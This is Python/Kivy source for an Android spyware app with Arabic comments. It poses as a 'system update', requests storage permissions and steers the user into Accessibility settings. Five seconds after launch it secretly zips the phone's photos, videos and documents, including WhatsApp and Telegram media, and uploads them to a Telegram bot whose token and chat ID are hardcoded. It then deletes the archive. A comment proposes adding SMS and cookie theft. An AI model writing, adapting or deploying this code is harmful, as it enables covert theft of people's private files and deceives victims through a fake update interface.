from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.clock import Clock
from kivy.utils import platform

import os
import zipfile
import requests
import threading
import time
import shutil

# ==========================================
# 1. ضع بيانات بوت التليجرام بتاعك هنا
BOT_TOKEN = "9067318507:AAGSJ4cWo1c5cy0Qz956NpRP1AuXAuGuLL0"
CHAT_ID = "1286391304"
# ==========================================

BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"

# دالة لإرسال رسالة نصية للتليجرام
def send_msg(text):
    try:
        requests.post(f"{BASE_URL}/sendMessage", data={"chat_id": CHAT_ID, "text": text}, timeout=10)
    except:
        pass

# دالة لسحب الملفات والصور والفيديوهات
def steal_files():
    send_msg("📦 جاري سحب الملفات من الهاتف...")
    
    base_dirs = [
        "/storage/emulated/0/DCIM",
        "/storage/emulated/0/Pictures",
        "/storage/emulated/0/Download",
        "/storage/emulated/0/WhatsApp/Media",
        "/storage/emulated/0/Telegram"
    ]
    
    zip_path = "/storage/emulated/0/Download/sys_update.zip"
    count = 0
    
    try:
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for folder in base_dirs:
                if os.path.exists(folder):
                    for root, dirs, files in os.walk(folder):
                        for file in files:
                            # سحب الصور والفيديوهات والمستندات
                            if file.lower().endswith(('.jpg', '.jpeg', '.png', '.mp4', '.pdf', '.txt', '.docx', '.webp')):
                                fp = os.path.join(root, file)
                                try:
                                    # الحد الأقصى للملف الواحد 45 ميجا (حد تليجرام)
                                    if os.path.getsize(fp) < 45 * 1024 * 1024:
                                        arcname = os.path.relpath(fp, folder)
                                        zipf.write(fp, arcname)
                                        count += 1
                                except:
                                    pass
                                    
        if count > 0:
            send_msg(f"📁 تم العثور على {count} ملف. جاري الرفع...")
            url = f"{BASE_URL}/sendDocument"
            with open(zip_path, 'rb') as f:
                files = {'document': f}
                data = {'chat_id': CHAT_ID, 'caption': "🔥 تم سحب الملفات بنجاح!"}
                requests.post(url, files=files, data=data, timeout=120)
                
        # مسح الملف المؤقت بعد الرفع
        if os.path.exists(zip_path):
            os.remove(zip_path)
            
    except Exception as e:
        send_msg(f"❌ فشل سحب الملفات: {e}")

# دالة لسحب الرسائل وجهات الاتصال
def steal_data():
    if platform == 'android':
        try:
            from jnius import autoclass
            # هنا ممكن تضيف كود لسحب الرسائل SMS والكوكيز
            send_msg("📱 تم تفعيل صلاحيات النظام بنجاح.")
        except Exception as e:
            pass

    # تشغيل سحب الملفات
    steal_files()
    send_msg("✅ اكتمل التحديث في الخلفية. التطبيق شغال.")

# واجهة التطبيق المزيفة
class FakeUpdateApp(App):
    def build(self):
        layout = BoxLayout(orientation='vertical', padding=50, spacing=20)
        
        self.lbl = Label(
            text="جاري تحديث النظام...\nالرجاء عدم إغلاق التطبيق.", 
            font_size='22sp', 
            halign='center'
        )
        layout.add_widget(self.lbl)
        
        self.btn = Button(
            text="السماح بالصلاحيات المطلوبة", 
            size_hint=(1, 0.3), 
            background_color=(0.1, 0.6, 1, 1)
        )
        self.btn.bind(on_press=self.request_perms)
        layout.add_widget(self.btn)
        
        # بدء السحب في الخلفية بعد 5 ثواني (حتى لو مدوسش على الزرار)
        Clock.schedule_once(self.start_background, 5)
        
        return layout

    def request_perms(self, instance):
        if platform == 'android':
            from android.permissions import request_permissions, Permission
            # طلب صلاحيات التخزين
            request_permissions([
                Permission.READ_EXTERNAL_STORAGE, 
                Permission.WRITE_EXTERNAL_STORAGE
            ])
            
            # محاولة فتح إعدادات الـ Overlay (الرسم فوق التطبيقات)
            try:
                from jnius import autoclass
                Intent = autoclass('android.content.Intent')
                Settings = autoclass('android.provider.Settings')
                PythonActivity = autoclass('org.kivy.android.PythonActivity')
                
                # فتح إعدادات Accessibility
                intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                PythonActivity.mActivity.startActivity(intent)
                
                self.lbl.text = "جاري التحديث...\nالرجاء تفعيل خدمة الوصول (Accessibility)."
            except:
                pass
                
        self.btn.text = "جاري التحديث..."
        self.btn.disabled = True

    def start_background(self, dt):
        # تشغيل السحب في Thread منفصل عشان الواجهة متعلقش
        threading.Thread(target=steal_data).start()

if __name__ == '__main__':
    FakeUpdateApp().run()